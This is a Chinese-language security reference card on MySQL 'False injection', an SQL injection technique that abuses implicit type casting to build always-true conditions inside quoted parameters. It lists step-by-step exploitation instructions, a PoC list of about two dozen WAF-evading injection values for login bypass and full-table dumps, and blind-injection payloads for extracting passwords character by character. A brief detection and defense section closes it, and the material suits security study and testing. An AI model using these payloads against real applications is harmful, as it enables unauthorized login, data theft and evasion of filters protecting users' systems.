---
id: web-generic-sqli-mysql-false-injection-implicit-cast-constant-true
title: MySQL False 注入：用隐式类型转换把字符串当 0，以算术/位运算在引号内构造恒真条件绕过过滤
type: scenario
domain: web
path: web/generic/sqli
technique: mysql-false-injection-implicit-cast-constant-true
aliases:
- False 注入
- MySQL 隐式类型转换注入
- username=0 万能条件
- 引号内恒真 payload
- 安全等于 0<=>1 恒真
- 位运算竖线 0 恒真
- 无 and/or 的布尔盲注
tags:
- sqli
- mysql
- implicit-cast
- waf-bypass
- boolean-blind
- login-bypass
- operator
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V859
  verified_at: '2026-11-16T13:00:05+08:00'
  notes: 已对照原文10042全文（0 本地图，正文外链图未下载）核对 False 注入一节：username=0 隐式转换返回全表/数字开头列截断、插入值 '+','-','*','/6#','%1#','&0#','|0#','^0#','<<0#','>>0#','=0<=>1#','=0<>0#','>-1#','+1 is not null#','in(-1,1)#','not in(1,0)#','like 1#','REGEXP 1#','BETWEEN 1 AND 1#','div 1#','xor 1#','=round(0,1)='1','<>ifnull(1,2)='1' 与原文一致；挑战题过滤表、盲注 payload admin'^!(mid((passwd)from(-N))='候选')='1 及脚本一致。修正一处可复现性错误：原文列出的是插入值与拼接结果，卡片原把拼接后的 ''+'' 等当作替换 $u 的插入值，照抄会拼成 '''+'''（字符串 '+'）而非常量 0；已改为『插入值→拼接结果』两列并修正一句话/原理/步骤2。未验证点：未实机跑 MySQL，原文外链截图未随文下载。
---

## 一句话结论

当注入点位于引号内、且 `and`/`or`/空格/等号等被过滤时，可以利用 MySQL 把字符串与数字比较时的隐式类型转换（非数字开头的字符串转成 0）构造恒真条件：在引号内插入 `'+'`、`'|0#`、`'=0<=>1#`、`'>-1#` 等，使 `where username='$u'` 分别拼成 `where username=''+''`、`where username=''|0#`、`where username=''=0<=>1#` 一类的恒真比较，直接返回全表数据或绕过登录；该原语还能用于布尔盲注（如异或比较 `'^!(mid(passwd from(-N))='候选')='1`），全程不出现 `and`/`or`/空格。

## 原理

- **隐式类型转换**：MySQL 在字符串与数字比较时把字符串转成浮点数；字符串无法解析为数字时转换结果为 0 并产生 warning。于是 `select * from user where username = 0` 对 username 为非数字字符串的行全部成立（`0=0`），返回全表；若列值以数字开头（如 `1abc`），会截断取数字部分再比较，`1=0` 不成立。
- **引号内构造 0**：拼接型 SQL `where username='$u'` 中，插入值先用 `'` 闭合模板的左引号，再用运算符与字符串/数字运算得到 0，末尾用 `'`、`#` 或 `-- ` 处理模板的右引号。原文给出的插入值（括号内为拼接后的 WHERE 片段）：
  - 算术：`'+'`（`username=''+''`）、`'-'`（`username=''-''`）、`'*'`（`username=''*''`）、`'/6#`（`username=''/6#'`）、`'%1#`（`username=''%1#'`）；
  - 位运算：`'&0#`、`'|0#`、`'^0#`、`'<<0#`、`'>>0#`（拼接为 `username=''&0#'` 等）；
  - 比较/其他：`'=0<=>1#`、`'=0<>0#`、`'>-1#`、`'+1 is not null#`、`'in(-1,1)#`、`'not in(1,0)#`、`'like 1#`、`'REGEXP 1#`、`'BETWEEN 1 AND 1#`、`'div 1#`、`'xor 1#`（拼接为 `username=''=0<=>1#'` 等）。
  最终整条 WHERE 变成恒真，即得到「万能密码」式的效果，且 payload 里不需要 `and`/`or`/空格/等号（后几种用 `<=>`、`<>`、`>-1` 等替代）。
- **为什么能绕过**：常见 WAF/黑名单按 `and|or| |*|#|;|,|is|union|like|regexp|for|--|||&` 等关键词过滤，而上述 payload 用算术、位运算与比较运算符组合表达同一语义，或仅需 `+ - * / % | & ^` 等符号；`#` 也可换成 `-- ` 或 `--+`。
- **盲注变体**：异或会把两侧字符串都转浮点 0，`0=0^0 -> 1^0 -> 1`。在只能回显 username 的二次查询里可用 `admin'^!(mid((passwd)from(-N))='候选字符')='1` 逐位判断密码；前半段任意字符串均可，admin 并非必需。

## 触发条件

- 后端 MySQL（或兼容隐式转换的数据库）且存在字符串拼接 SQL，可控内容位于单引号内。
- 目标过滤了 `and`/`or`/空格等常用词，但未过滤（或允许）算术/位运算/比较运算符。
- 比较的列多为非数字开头的字符串时，恒真效果最好（数字开头会被截断为数值比较）。

## 利用步骤

1. 确认闭合方式与过滤表：`'`、`''`、`')` 等试探；观察响应中哪些关键字报「illegal char」。
2. 选择未被过滤的运算符构造 0：先用 `?id=1' and 1=1` 类常规 payload 被拦后，改用 `?username='|0#`、`?username='=0<=>1#` 等（作为模板引号内的插入值）直接提交。
3. 登录/查询：若 WHERE 返回全表或第一行即 admin，说明恒真成立，按业务逻辑拿到管理员或全量数据。
4. 盲注：在存在二次回显的查询（show 等）用 `mid(...)='候选'` 配合 `^`/`!` 构造真假，写脚本逐位判定。
5. 记录被过滤字符，必要时组合 `%09`/`/**/` 替代空格。

## PoC

引号内的插入值（替换 `$u`；注释为拼接后的 WHERE 片段）：

```sql
-- 假设拼接：select role from `user` where username ='$u'
-- 插入值            拼接结果
'+'                 -- username=''+''
'-'                 -- username=''-''
'*'                 -- username=''*''
'/6#                -- username=''/6#'
'%1#                -- username=''%1#'
'&0#                -- username=''&0#'
'|0#                -- username=''|0#'
'^0#                -- username=''^0#'
'<<0#               -- username=''<<0#'
'>>0#               -- username=''>>0#'
'=0<=>1#            -- username=''=0<=>1#'
'=0<>0#             -- username=''=0<>0#'
'>-1#               -- username=''>-1#'
'+1 is not null#    -- username=''+1 is not null#'
'in(-1,1)#          -- username=''in(-1,1)#'
'not in(1,0)#       -- username=''not in(1,0)#'
'like 1#            -- username=''like 1#'
'REGEXP 1#          -- username=''REGEXP 1#'
'BETWEEN 1 AND 1#   -- username=''BETWEEN 1 AND 1#'
'div 1#             -- username=''div 1#'
'xor 1#             -- username=''xor 1#'
'=round(0,1)='1     -- username=''=round(0,1)='1'
'<>ifnull(1,2)='1   -- username=''<>ifnull(1,2)='1'
```

直接验证隐式转换：

```sql
select * from user where username = 0;   -- 返回 username 非数字字符串的全部行
```

盲注 payload 示例（过滤了 and/or/&/|/空格等时）：

```
username=admin'^!(mid((passwd)from(-1))='a')='1
username='^(mid((select database())from(-1))='c')='1
```

## 变体与关联

- 与 XOR 盲注卡的区别：[[web-generic-sqli-xor-boolean-oracle-no-equal-sign]] 用 `^` 替代等号做时间 oracle；本卡的核心是「隐式类型转换 + 运算符构造 0」得到恒真 WHERE，可直接登录绕过或配合异或做布尔盲注。
- 相关：[[web-generic-sqli-mysql-escape-function-numeric-context-bypass]]（数字型上下文使转义函数失效）、[[web-generic-sqli-gbk-wide-byte-escape-bypass]]（引号转义绕过的另一条路）、[[web-generic-sqli-php-md5-raw-true-binary-ffifdyop]]（md5 raw 二进制带出 `'or'` 的万能密码）。
- 边界：列值以数字开头时隐式转换按数字截断，恒真不成立；严格模式/强类型驱动/参数化查询下不成立。

## 检测与防御

- 修复：使用参数化查询/预编译，杜绝拼接；对数值型参数强制类型转换（`intval`）。
- 检测：请求参数中出现 `|0#`、`^0#`、`<=>1`、`''+''`、`from(-` 等特征；同一参数高频变化且响应长度/内容在真假间抖动；WAF 规则补充算术/位运算符号组合。
- 加固：数据库严格模式、错误不回显、WAF 对 `+ - * / % & | ^ << >>` 与比较运算符组合的上下文规则。
